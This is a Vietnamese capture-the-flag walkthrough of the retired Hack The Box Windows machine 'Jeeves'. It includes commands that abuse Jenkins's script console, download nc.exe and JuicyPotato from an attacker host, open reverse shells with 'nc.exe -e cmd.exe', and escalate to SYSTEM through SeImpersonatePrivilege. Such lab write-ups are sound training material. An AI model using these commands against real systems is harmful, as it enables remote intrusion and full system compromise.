# Jeeves

- **Loại:** Machine
- **OS:** Windows
- **Độ khó:** Medium
- **Trạng thái:** Retired

## Tóm tắt (Attack Path)

`Nmap + ffuf (Port 50000 Jenkins)` → `Jenkins Script Console (RCE với nc.exe)` → `Privilege Escalation (JuicyPotato - SeImpersonatePrivilege)` → `SYSTEM Shell` → `Đọc flag trong NTFS Alternate Data Streams (hm.txt:root.txt)`

---

# 1. Reconnaissance

## 1.1 Nmap

Quét cổng và dịch vụ trên máy mục tiêu:

```bash
sudo nmap -Pn -sC -sV -oA nmap 10.129.228.112
```

![step-01](images/step-01.png)

## 1.2 Fuzzing đường dẫn với ffuf

Fuzz các đường dẫn trên dịch vụ web chạy ở cổng `50000` (phát hiện trang quản trị Jenkins):

```bash
ffuf -u http://10.129.228.112:50000/FUZZ -w /usr/share/seclists/Discovery/Web-Content/DirBuster-2007_directory-list-2.3-medium.txt -fc 404
```

![step-02](images/step-02.png)

![step-03](images/step-03.png)

![step-04](images/step-04.png)

![step-05](images/step-05.png)

![step-06](images/step-06.png)

# 2. Initial Access

## 2.1 Thực thi lệnh qua Jenkins & Reverse Shell

Tải `nc.exe` từ máy Kali về `C:\Windows\Temp\nc.exe`:

```powershell
powershell -c "Invoke-WebRequest -Uri http://10.10.15.80/nc.exe -OutFile C:\Windows\Temp\nc.exe"
```

![step-07](images/step-07.png)

![step-08](images/step-08.png)

![step-09](images/step-09.png)

Kích hoạt reverse shell kết nối về máy Kali:

```cmd
C:\Windows\Temp\nc.exe -e cmd.exe 10.10.15.80 4444
```

![step-10](images/step-10.png)

![step-11](images/step-11.png)

# 3. Privilege Escalation

## 3.1 Khai thác SeImpersonatePrivilege với JuicyPotato

![step-12](images/step-12.png)

Tải `JuicyPotato.exe` về thư mục làm việc của Jenkins:

```powershell
powershell -c "Invoke-WebRequest -Uri http://10.10.15.80/JuicyPotato.exe -OutFile C:\Users\Administrator\.jenkins\workspace\revershell\JuicyPotato.exe"
```

Chạy `JuicyPotato.exe` ở chế độ test mode (`-z`) để kiểm tra CLSID có thể impersonate lên `SYSTEM`:

```cmd
JuicyPotato.exe -t * -p C:\Windows\System32\cmd.exe -l 1337 -z
```

![step-13](images/step-13.png)

Tạo batch file trung gian `shell.bat` và thực thi qua `JuicyPotato.exe` để nhận shell quyền `SYSTEM`:

```cmd
echo C:\Users\Administrator\.jenkins\workspace\revershell\nc.exe -e cmd.exe 10.10.15.80 5555 > C:\Users\Administrator\.jenkins\workspace\revershell\shell.bat
JuicyPotato.exe -t * -p C:\Users\Administrator\.jenkins\workspace\revershell\shell.bat -l 1337
```

![step-14](images/step-14.png)

![step-15](images/step-15.png)

![step-16](images/step-16.png)

## 3.2 Đọc root.txt từ NTFS Alternate Data Streams (ADS)

![step-17](images/step-17.png)

![step-18](images/step-18.png)

Sử dụng `dir /r` để kiểm tra các luồng dữ liệu ẩn (Alternate Data Streams - ADS) của tệp `hm.txt`:

```cmd
dir /r C:\Users\Administrator\Desktop\hm.txt
```

- `dir /r` hiển thị thông tin về tệp, bao gồm cả **Alternate Data Streams (ADS)** nếu có.
- ADS là tính năng của hệ thống tệp **NTFS** cho phép một tệp chứa nhiều luồng dữ liệu ngoài nội dung chính.

![step-19](images/step-19.png)

Đọc nội dung `root.txt` ẩn trong luồng dữ liệu phụ của `hm.txt`:

```cmd
more < C:\Users\Administrator\Desktop\hm.txt:root.txt
```

![step-20](images/step-20.png)
